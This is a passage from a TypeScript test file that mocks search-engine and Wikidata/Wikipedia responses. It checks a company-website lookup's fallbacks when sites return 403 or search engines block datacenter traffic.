            sourcesChecked: expect.arrayContaining(['web_search', 'website_crawl']),
            searchSnippetsRead: 1,
            websitePagesRead: 1,
          },
        },
      },
    });

    // Case 2: Discovered site is blocked (403), so crawler emits synthesized_dom page from search results.
    fixtures.fetch = async (url) => {
      const href = String(url);
      if (href.startsWith('https://www.bing.com/search')) {
        return new Response(BING_HTML, {
          status: 200,
          headers: { 'content-type': 'text/html; charset=utf-8' },
        });
      }
      return new Response('', { status: 403 });
    };

    const synthBody = await (
      await post(
        app,
        API,
        { website: '', descriptionHint: 'НордЛогистик складская логистика' },
        token,
      )
    ).text();
    const synthEvents = eventsFrom(synthBody);
    const synthPage = synthEvents.find((event) => event.type === 'page');
    expect(synthPage).toBeDefined();
    if (synthPage?.type !== 'page') throw new Error('Expected synthesized search page event');
    expect(synthPage.page).toMatchObject({
      status: 'ok',
      renderMode: 'synthesized_dom',
    });
    expect(synthPage.page.sanitizedHtml).toContain('НордЛогистик');
    expect(synthEvents.some((event) => event.type === 'fallback')).toBe(false);

    // Case 3: Datacenter IP fallback to official Wikidata P856 + Wikipedia REST API when Bing/DDG return 0/202.
    const wikimediaFetch: FetchLike = async (url) => {
      const href = String(url);
      if (href.startsWith('https://www.bing.com/search')) {
        return new Response('<html><body></body></html>', { status: 200 });
      }
      if (href.startsWith('https://html.duckduckgo.com/html/')) {
        return new Response('Unfortunately, bots use DuckDuckGo', { status: 202 });
      }
      if (href.startsWith('https://www.wikidata.org/w/api.php?action=wbsearchentities')) {
        return new Response(
          JSON.stringify({
            search: [{ id: 'Q4403394', label: 'СКБ Контур', description: 'ИТ-компания' }],
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }
      if (href.startsWith('https://www.wikidata.org/w/api.php?action=wbgetentities')) {
        return new Response(
          JSON.stringify({
            entities: {
              Q4403394: {
                labels: { ru: { value: 'СКБ Контур' } },
                descriptions: { ru: { value: 'Российский разработчик веб-сервисов для бизнеса' } },
                claims: {
                  P856: [{ mainsnak: { datavalue: { value: 'https://nordlog.example.ru/' } } }],
                },
              },
            },
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }
      if (href.startsWith('https://ru.wikipedia.org/w/api.php')) {
        return new Response(JSON.stringify({ query: { search: [] } }), {
          status: 200,
          headers: { 'content-type': 'application/json' },
        });
      }
      return new Response('', { status: 404 });
    };

    const wmOutcome = await searchOpenWeb('СКБ Контур', wikimediaFetch);
    expect(wmOutcome).toMatchObject({
      status: 'ok',
      provider: 'wikimedia',
      results: [
        expect.objectContaining({
          title: 'СКБ Контур',
          url: 'https://nordlog.example.ru/',
          source: 'wikimedia',
        }),
      ],
    });
  });
});
